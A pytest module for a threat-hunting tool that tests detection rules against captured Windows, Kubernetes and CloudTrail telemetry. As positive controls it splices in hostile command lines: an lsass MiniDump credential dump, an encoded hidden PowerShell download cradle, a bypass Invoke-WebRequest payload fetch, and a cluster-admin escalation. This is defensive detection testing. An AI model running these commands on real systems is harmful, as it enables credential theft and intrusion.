"""Adapter-to-rule contracts on captured records.

The synthetic generator is the rule authors' picture of a Windows estate; these fixtures
are what an estate actually emits (tests/fixtures/real_shaped/*/PROVENANCE.md). Each
test runs the full adapter path and then the rules, so a vocabulary the adapter emits
and a rule assumes are checked against each other on real shapes -- the gap that hid the
exec verb, the 101 status and the ServiceAccount spelling until M14
(docs/test-quality-root-causes.md, RC2/RC4).

Two kinds of assertion live here:

* pinned behaviour -- what the rules do on this corpus today, false positives included,
  so the cost cannot change unnoticed;
* strict-xfail targets -- what the M14 report says they should do. When a fix lands the
  target passes, the suite goes red on purpose, and the pinned assertion is updated in
  the same change.
"""

from __future__ import annotations

import json
from pathlib import Path

import pytest

from ath.environment import build_environment_model
from ath.hunting import run_hunt
from ath.hunting.base import OFFICE_APPLICATIONS
from ath.hunting.finding import Severity
from ath.schema import EVENT_CONTROL, EVENT_LOGON, EVENT_NETWORK, EVENT_PROCESS, SIG_UNKNOWN
from ath.telemetry.cloudtrail_source import AUTH_EVENTS, CloudTrailSource
from ath.telemetry.k8s_audit_source import _EXEC_VERBS, K8sAuditSource
from ath.telemetry.loader import Telemetry
from ath.telemetry.winlogbeat_source import WinlogbeatSource
from ath.triage import Disposition, assess_findings

REAL = Path(__file__).parent / "fixtures" / "real_shaped"
DEDALE = REAL / "dedale"
K8S = REAL / "k8s_ci"
CLOUDTRAIL = REAL / "cloudtrail_shaped"


def _telemetry(result) -> Telemetry:
    return Telemetry(
        processes=result.tables[EVENT_PROCESS], network=result.tables[EVENT_NETWORK],
        logons=result.tables[EVENT_LOGON], controls=result.tables[EVENT_CONTROL],
    )


def _dedale_record(template: dict, **process) -> dict:
    """A record shaped exactly like the fixture's Sysmon 1 lines, with a new process."""
    record = json.loads(json.dumps(template))
    record["process"].update(process)
    record["winlog"]["record_id"] = 9_999_990 + hash(process.get("command_line", "")) % 1000
    record["@timestamp"] = "2024-12-25T09:30:00.000Z"
    return record


# ======================================================================================
# DEDALE: a Windows boot hour
# ======================================================================================


@pytest.fixture(scope="module")
def dedale():
    return WinlogbeatSource(DEDALE).load()


@pytest.fixture(scope="module")
def dedale_telemetry(dedale) -> Telemetry:
    return _telemetry(dedale)


@pytest.fixture(scope="module")
def dedale_sysmon1_template() -> dict:
    for line in (DEDALE / "client2_2024-12-25_boot.jsonl").read_text(encoding="utf-8").splitlines():
        record = json.loads(line)
        if record["winlog"]["event_id"] == 1 and record["process"].get("parent"):
            return record
    raise AssertionError("fixture has no Sysmon 1 record")


def test_dedale_corpus_is_the_boot_chain_the_generator_never_had(dedale_telemetry) -> None:
    procs = dedale_telemetry.processes
    assert (procs["process_name"] == "lsass.exe").any()
    assert (procs.loc[procs["process_name"] == "lsass.exe", "parent_process_name"] == "wininit.exe").all()
    assert (procs["parent_process_name"] == "CompatTelRunner.exe").any()
    assert (procs["process_name"] == "soffice.bin").any()
    assert set(dedale_telemetry.logons["logon_type"].dropna().astype(int)) >= {5}
    assert (procs["signature_status"] == SIG_UNKNOWN).all()


def test_dedale_benign_boot_hour_is_silent(dedale_telemetry) -> None:
    """Regression artifact of M14 (M15-3, fixed): ATH-004 fired on ``lsass.exe``'s own
    image path once per host per boot, 30 findings a day on a benign estate. The boot
    record is still in the corpus (asserted above); the rule now reads argv[0] as what
    the process *is*, not what it references, and the benign hour is silent."""
    assert run_hunt(dedale_telemetry).findings == []


def test_spliced_credential_dump_fires_through_the_adapter(tmp_path, dedale_sysmon1_template) -> None:
    """Positive control through the real path: a comsvcs MiniDump shaped like a DEDALE
    record must fire ATH-004 with the spliced event cited, and ATH-004 and ATH-014 (v8,
    which reads the same procedure as a credential-store access) must be the only
    findings: the boot chain beside it, ``lsass.exe`` included, stays silent."""
    src = DEDALE / "client2_2024-12-25_boot.jsonl"
    spliced = _dedale_record(
        dedale_sysmon1_template, name="rundll32.exe", executable=r"C:\Windows\System32\rundll32.exe",
        command_line=r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 712 C:\Users\Public\lsass.dmp full",
        parent={"name": "cmd.exe", "pid": 7777, "executable": r"C:\Windows\System32\cmd.exe"},
    )
    (tmp_path / "boot.jsonl").write_text(src.read_text(encoding="utf-8") + json.dumps(spliced) + "\n", encoding="utf-8")
    telemetry = _telemetry(WinlogbeatSource(tmp_path).load())
    findings = run_hunt(telemetry).findings
    dump = [f for f in findings if f.rule_id == "ATH-004" and "comsvcs.dll MiniDump" in f.metadata.get("indicators", ())]
    assert len(dump) == 1
    store = [f for f in findings if f.rule_id == "ATH-014"]
    assert len(store) == 1 and store[0].event_ids == dump[0].event_ids
    assert sorted(findings, key=lambda f: f.rule_id) == dump + store
    cited = telemetry.processes[telemetry.processes["event_id"].isin(dump[0].event_ids)]
    assert (cited["process_name"] == "rundll32.exe").all()


def test_spliced_office_spawn_fires_through_the_adapter(tmp_path, dedale_sysmon1_template) -> None:
    spliced = _dedale_record(
        dedale_sysmon1_template, name="powershell.exe", executable=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        command_line="powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
        parent={"name": "WINWORD.EXE", "pid": 7778, "executable": r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"},
    )
    (tmp_path / "boot.jsonl").write_text(
        (DEDALE / "client2_2024-12-25_boot.jsonl").read_text(encoding="utf-8") + json.dumps(spliced) + "\n", encoding="utf-8")
    fired = {f.rule_id for f in run_hunt(_telemetry(WinlogbeatSource(tmp_path).load())).findings}
    assert {"ATH-001", "ATH-002"} <= fired


def test_libreoffice_spawning_an_interpreter_is_an_office_spawn(tmp_path, dedale_sysmon1_template) -> None:
    """M15-5, fixed: on DEDALE's attack day the lure was opened by LibreOffice, whose
    ``soffice.bin`` is the process that spawns, and ATH-001 did not know the name. The
    spliced spawn is shaped like the corpus's own ``soffice.exe -> soffice.bin`` records."""
    spliced = _dedale_record(
        dedale_sysmon1_template, name="powershell.exe", executable=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        command_line="powershell.exe -ExecutionPolicy Bypass -Command Invoke-WebRequest -Uri http://172.19.1.1/x.zip -OutFile C:\\Users\\client2\\AppData\\Roaming\\x.zip",
        parent={"name": "soffice.bin", "pid": 7779, "executable": r"C:\Program Files (x86)\LibreOffice 4\program\soffice.bin"},
    )
    (tmp_path / "boot.jsonl").write_text(
        (DEDALE / "client2_2024-12-25_boot.jsonl").read_text(encoding="utf-8") + json.dumps(spliced) + "\n", encoding="utf-8")
    findings = run_hunt(_telemetry(WinlogbeatSource(tmp_path).load())).findings
    office = [f for f in findings if f.rule_id == "ATH-001"]
    assert len(office) == 1
    assert office[0].metadata["parent_process"] == "soffice.bin"
    # The corpus's own LibreOffice launch (soffice.exe -> soffice.bin) is not a spawn.
    assert all(f.metadata["child_process"] == "powershell.exe" for f in office)


def test_office_application_vocabulary_includes_libreoffice() -> None:
    """External truth for OFFICE_APPLICATIONS: both process names LibreOffice uses on
    the captured DEDALE records (``soffice.exe`` launcher, ``soffice.bin`` worker)."""
    assert {"soffice.bin", "soffice.exe"} <= set(OFFICE_APPLICATIONS)


# ======================================================================================
# Kubernetes CI: a real apiserver
# ======================================================================================


@pytest.fixture(scope="module")
def k8s():
    return K8sAuditSource(K8S, cluster="ci").load()


@pytest.fixture(scope="module")
def k8s_telemetry(k8s) -> Telemetry:
    return _telemetry(k8s)


def test_k8s_corpus_execs_are_ingested_with_the_canonical_verb(k8s) -> None:
    """Regression artifact: before M14, 0 of 5,962 execs in this run were ingested."""
    controls = k8s.tables[EVENT_CONTROL]
    execs = controls[controls["resource_type"] == "pods/exec"]
    assert len(execs) == 3
    assert set(execs["verb"]) == {"exec"}
    assert set(execs["decision"]) == {"allowed"}


def test_k8s_corpus_exec_verbs_observed_are_all_mapped() -> None:
    """External truth for _EXEC_VERBS: every verb an apiserver used for pods/exec in the
    captured corpus must be in the set, or the next version's spelling silently blinds K8S-002."""
    observed = set()
    for line in (K8S / "kube-apiserver-audit.sample.log").read_text(encoding="utf-8").splitlines():
        event = json.loads(line)
        ref = event.get("objectRef") or {}
        if ref.get("resource") == "pods" and ref.get("subresource") == "exec":
            observed.add(event["verb"])
    assert observed
    assert observed <= _EXEC_VERBS


def test_k8s_corpus_subjects_are_spelled_as_callers(k8s) -> None:
    controls = k8s.tables[EVENT_CONTROL]
    grants = controls[controls["resource_type"] == "clusterrolebindings"]
    sa_targets = [t for t in grants["target_actor"] if "default" in t]
    assert sa_targets
    assert all(t.startswith("system:serviceaccount:") for t in sa_targets)


def test_k8s_corpus_representation_gaps_are_counted(k8s) -> None:
    """serviceaccounts/token and secrets reads have no table yet (M15-2): they must show
    up as unmapped issues, never vanish."""
    reasons = " ".join(i.reason for i in k8s.issues)
    assert "serviceaccounts/token" in reasons
    assert "get on secrets" in reasons


def test_k8s_corpus_grantors_carry_their_superuser_group(k8s) -> None:
    """Regression artifact (M15-3): the feature that separates every CI grant from the
    modelled escalation, the grantor's ``system:masters`` membership, was parsed and
    dropped by the adapter before this milestone."""
    controls = k8s.tables[EVENT_CONTROL]
    grants = controls[controls["resource_type"] == "clusterrolebindings"]
    assert len(grants) == 5
    assert set(grants["actor"]) == {"system:apiserver", "kubecfg"}
    assert all("system:masters" in g.split(",") for g in grants["actor_groups"])


def test_k8s_benign_bootstrap_is_silent(k8s_telemetry) -> None:
    """M15-3, fixed: 55 K8S-001 findings in 38 minutes of CI (2,070/day), all
    cluster-admin grants by ``system:masters`` superusers -- the apiserver's bootstrap
    binding to ``system:masters`` itself and the e2e harness's per-test-namespace grants.
    Both are read off the audit record (asserted above), not off how often they recur."""
    assert run_hunt(k8s_telemetry).findings == []


def _spliced_grant(lines: list[str], username: str, groups: list[str], grantee_ns: str, grantee: str) -> dict:
    """A cluster-admin binding shaped like the corpus's per-test grants, by a chosen caller."""
    template = next(json.loads(l) for l in lines if json.loads(l).get("objectRef", {}).get("resource") == "clusterrolebindings"
                    and "default" in json.dumps(json.loads(l).get("requestObject", {}).get("subjects", [])))
    event = json.loads(json.dumps(template))
    event["user"] = {"username": username, "groups": groups}
    event["auditID"] = "spliced-grant-1"
    event["objectRef"]["name"] = "escalate"
    event["requestObject"]["metadata"] = {"name": "escalate"}
    event["requestObject"]["subjects"] = [{"kind": "ServiceAccount", "name": grantee, "namespace": grantee_ns}]
    event["stageTimestamp"] = template["stageTimestamp"][:17] + "30.000000Z"
    return event


def test_spliced_escalation_by_a_service_account_fires_through_the_adapter(tmp_path) -> None:
    """Positive control on the real corpus: the INC-005 shape, a service account with no
    superuser group binding cluster-admin to another service account, fires K8S-001
    beside the silent bootstrap and harness grants."""
    lines = (K8S / "kube-apiserver-audit.sample.log").read_text(encoding="utf-8").splitlines()
    spliced = _spliced_grant(lines, "system:serviceaccount:ci:ci-deployer",
                             ["system:serviceaccounts", "system:serviceaccounts:ci", "system:authenticated"], "ci", "ci-runner")
    (tmp_path / "audit.log").write_text("\n".join(lines + [json.dumps(spliced)]) + "\n", encoding="utf-8")
    findings = run_hunt(_telemetry(K8sAuditSource(tmp_path, cluster="ci").load())).findings
    assert [f.rule_id for f in findings] == ["K8S-001"]
    assert findings[0].user == "system:serviceaccount:ci:ci-runner"
    assert findings[0].metadata["actor"] == "system:serviceaccount:ci:ci-deployer"


def test_spliced_grant_by_an_rbac_admin_still_fires_through_the_adapter(tmp_path) -> None:
    """A kubeadm-style administrator is not ``system:masters``; its grant still fires."""
    lines = (K8S / "kube-apiserver-audit.sample.log").read_text(encoding="utf-8").splitlines()
    spliced = _spliced_grant(lines, "kubernetes-admin", ["kubeadm:cluster-admins", "system:authenticated"], "ci", "ci-runner")
    (tmp_path / "audit.log").write_text("\n".join(lines + [json.dumps(spliced)]) + "\n", encoding="utf-8")
    findings = run_hunt(_telemetry(K8sAuditSource(tmp_path, cluster="ci").load())).findings
    assert [f.rule_id for f in findings] == ["K8S-001"]
    assert findings[0].metadata["actor"] == "kubernetes-admin"


def test_k8s_exec_after_grant_fires_through_the_adapter(tmp_path) -> None:
    """Splice a grantee's get-verb exec after a real per-test cluster-admin grant."""
    lines = (K8S / "kube-apiserver-audit.sample.log").read_text(encoding="utf-8").splitlines()
    grant = next(json.loads(l) for l in lines if json.loads(l).get("objectRef", {}).get("resource") == "clusterrolebindings"
                 and "default" in json.dumps(json.loads(l).get("requestObject", {}).get("subjects", [])))
    subject = grant["requestObject"]["subjects"][0]
    grantee = f"system:serviceaccount:{subject['namespace']}:{subject['name']}"
    template = next(json.loads(l) for l in lines if json.loads(l).get("objectRef", {}).get("subresource") == "exec")
    exec_event = json.loads(json.dumps(template))
    exec_event["user"] = {"username": grantee, "groups": ["system:serviceaccounts"]}
    exec_event["auditID"] = "spliced-exec-1"
    exec_event["stageTimestamp"] = grant["stageTimestamp"][:17] + "59.000000Z"
    (tmp_path / "audit.log").write_text("\n".join(lines + [json.dumps(exec_event)]) + "\n", encoding="utf-8")
    fired = {f.rule_id for f in run_hunt(_telemetry(K8sAuditSource(tmp_path, cluster="ci").load())).findings}
    assert "K8S-002" in fired


# ======================================================================================
# CloudTrail, shaped from the real trail
# ======================================================================================


@pytest.fixture(scope="module")
def cloudtrail():
    return CloudTrailSource(CLOUDTRAIL).load()


@pytest.fixture(scope="module")
def cloudtrail_telemetry(cloudtrail) -> Telemetry:
    return _telemetry(cloudtrail)


def test_cloudtrail_shaped_service_invoked_calls_are_attributed(cloudtrail) -> None:
    """Regression artifact: 57,912 such records were dropped before M14 step 1."""
    logons = cloudtrail.tables[EVENT_LOGON]
    assert (logons["user"] == "config.amazonaws.com").sum() == 8
    assert not any("no usable principal" in i.reason for i in cloudtrail.issues)


def test_cloudtrail_shaped_flood_is_represented_not_refused(cloudtrail) -> None:
    """The 40-record instance-launch flood, which used to be 40 unmapped issues.

    Same 40 records, same fixture: they are now 40 control rows describing a run of
    `ec2:instance`, and nothing about them is reported as a failure to normalise. The
    corpus is cut from the real trail, where this one shape is 68% of all records.
    """
    controls = cloudtrail.tables[EVENT_CONTROL]
    flood = controls[controls["resource_type"] == "ec2:instance"]
    assert len(flood) == 40
    assert set(flood["verb"]) == {"run"}
    assert cloudtrail.rows_read == 68
    assert cloudtrail.rows_kept == 68
    assert cloudtrail.issues == []


def test_cloudtrail_shaped_auth_vocabulary_covers_the_corpus() -> None:
    """External truth for AUTH_EVENTS: every sts/signin event in the corpus is recognised."""
    import gzip
    import tarfile
    names = set()
    with tarfile.open(CLOUDTRAIL / "flaws_shaped_cloudtrail_logs.tar") as archive:
        for member in archive:
            if member.isfile():
                for record in json.loads(gzip.decompress(archive.extractfile(member).read()))["Records"]:
                    if record["eventSource"] in ("sts.amazonaws.com", "signin.amazonaws.com"):
                        names.add(record["eventName"])
    assert names <= AUTH_EVENTS


def test_cloudtrail_shaped_pinned_findings(cloudtrail_telemetry) -> None:
    findings = run_hunt(cloudtrail_telemetry).findings
    by_rule = {}
    for f in findings:
        by_rule.setdefault(f.rule_id, []).append(f)
    assert set(by_rule) == {"ATH-005"}
    burst = by_rule["ATH-005"]
    assert len(burst) == 1
    assert burst[0].user == "backup"
    assert "No successful logon" in burst[0].reason
    # M15-3, fixed: a burst with no success was HIGH (35/36 on flaws.cloud); the grade
    # now follows the rule's own success condition.
    assert burst[0].severity is Severity.MEDIUM
    assert burst[0].metadata["succeeded"] is False
    assert "AWS-001" not in by_rule                   # attach was to backup, key creation for Level6 and denied


# ======================================================================================
# Triage across the corpora: the M15-4 determination
# ======================================================================================


def test_triage_veto_at_high_no_longer_stands_between_the_layer_and_a_benign_corpus(
    dedale_telemetry, k8s_telemetry, cloudtrail_telemetry,
) -> None:
    """M14 measured 124 of 124 real findings vetoed by ``graded_high_by_detection`` and
    asked whether the HIGH boundary should move. On the real-shaped corpora the answer
    is that the boundary was never the defect. 115 of the 124 were detection-precision
    false positives that no longer exist as findings (ATH-004 on ``lsass.exe``'s own
    image, K8S-001 on superuser grants; M15-1, M15-3); the rest were ATH-005 bursts
    with no success, graded HIGH by a rule whose own condition they did not meet, now
    MEDIUM (M15-2). After those fixes no finding on a benign corpus is HIGH+, so there
    is nothing for the veto to block and the boundary stays where it is.

    Pinned per corpus so a rule that gets noisier at HIGH shows up here as a veto count
    rather than as an argument for moving the boundary."""
    findings_by_corpus: dict[str, int] = {}
    vetoed_by_severity = 0
    corpora = (
        ("dedale", dedale_telemetry), ("k8s_ci", k8s_telemetry), ("cloudtrail", cloudtrail_telemetry),
    )
    for name, telemetry in corpora:
        findings = run_hunt(telemetry).findings
        assessments = assess_findings(findings, build_environment_model(telemetry))
        findings_by_corpus[name] = len(findings)
        vetoed_by_severity += sum(
            1 for a in assessments.values()
            if any(v.name == "graded_high_by_detection" for v in a.vetoes)
        )
    assert findings_by_corpus == {"dedale": 0, "k8s_ci": 0, "cloudtrail": 1}
    assert vetoed_by_severity == 0


def test_no_success_burst_is_needs_review_not_benign(cloudtrail_telemetry) -> None:
    """The one finding left on the corpora: ``backup``'s burst with no success.

    It is guessing that did not land (on flaws.cloud, CTF players), and *likely benign*
    would be the wrong verdict. ``needs_review`` with nothing either way is the honest
    reading, and it names the gap that remains after M15-4: the benign layer has no
    signal that reads logon evidence, so a service account's stale-password loop and a
    guesser look identical to it. That is missing evidence, not the HIGH boundary."""
    findings = run_hunt(cloudtrail_telemetry).findings
    assessments = assess_findings(findings, build_environment_model(cloudtrail_telemetry))
    assert len(assessments) == 1
    (assessment,) = assessments.values()
    assert assessment.disposition is Disposition.NEEDS_REVIEW
    assert assessment.vetoes == ()
    assert assessment.benign_signals == ()
